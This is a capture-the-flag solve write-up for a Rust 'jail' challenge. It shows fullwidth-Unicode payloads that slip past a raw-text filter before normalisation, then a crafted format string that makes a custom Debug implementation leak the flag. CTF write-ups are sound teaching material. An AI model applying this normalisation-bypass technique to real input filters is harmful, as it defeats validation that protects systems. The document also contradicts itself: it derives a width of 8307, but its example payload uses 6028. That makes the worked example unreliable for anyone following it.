# rustyjail solve

## Bug chain

The jail has two intended bugs/gates:

1. `raw_guard()` checks raw text before `fold_width()` converts fullwidth ASCII
   into normal ASCII. ASCII `fmt`, `rusty`, quotes, braces, digits, `+`, `#`,
   `?`, and `.` are blocked, but their fullwidth forms are not.
2. The flag is stored in `FlagShard`, erased behind `Box<dyn RustInternalAny>`.
   Its `Debug` implementation prints the flag only when the Rust `Formatter` has
   all of these properties:

```text
sign_plus == true
alternate == true
width == 2048 + (type_hash % 7000)
precision == sealed_len
```

Because this is a GZCTF DynamicContainer challenge, `sealed_len` can vary with
GZCTF's per-team `[TEAM_HASH]`. Always leak it first.

## Stage 1: bypass the filter and leak the contract

ASCII equivalent:

```text
fmt(rusty,"{:+#1.1?}")
```

Payload to send:

```text
ｆｍｔ（ｒｕｓｔｙ，＂｛：＋＃１．１？｝＂）
```

The output leaks fields similar to:

```text
type_hash: 0x906c5a07cf18b43b
sealed_len: <dynamic flag length>
debug_contract: "{:+#<width>.<precision>?}, where width = 2048 + (type_hash % 7000)"
```

For this binary, the intended width is stable:

```text
width = 2048 + (0x906c5a07cf18b43b % 7000) = 8307
precision = leaked sealed_len
```

## Stage 2: open the object

ASCII equivalent, replacing `<sealed_len>` with the leaked length:

```text
fmt(rusty,"{:+#8307.<sealed_len>?}")
```

For example, if `sealed_len` is `61`, send:

```text
ｆｍｔ（ｒｕｓｔｙ，＂｛：＋＃６０２８．６１？｝＂）
```

The output contains the dynamic flag:

```text
HIBCHB26{nfkc_fullwidth_plus_hash_debug_contract_<team hash>}
```

## Why this is Rust-themed

The leak relies on `std::fmt::Formatter` state (`sign_plus`, `alternate`,
`width`, `precision`) being forwarded through custom `Debug` implementations
into an erased, pinned, private object. Private fields and `dyn Any` do not help
when the program's own `Debug` code decides to reveal internals.
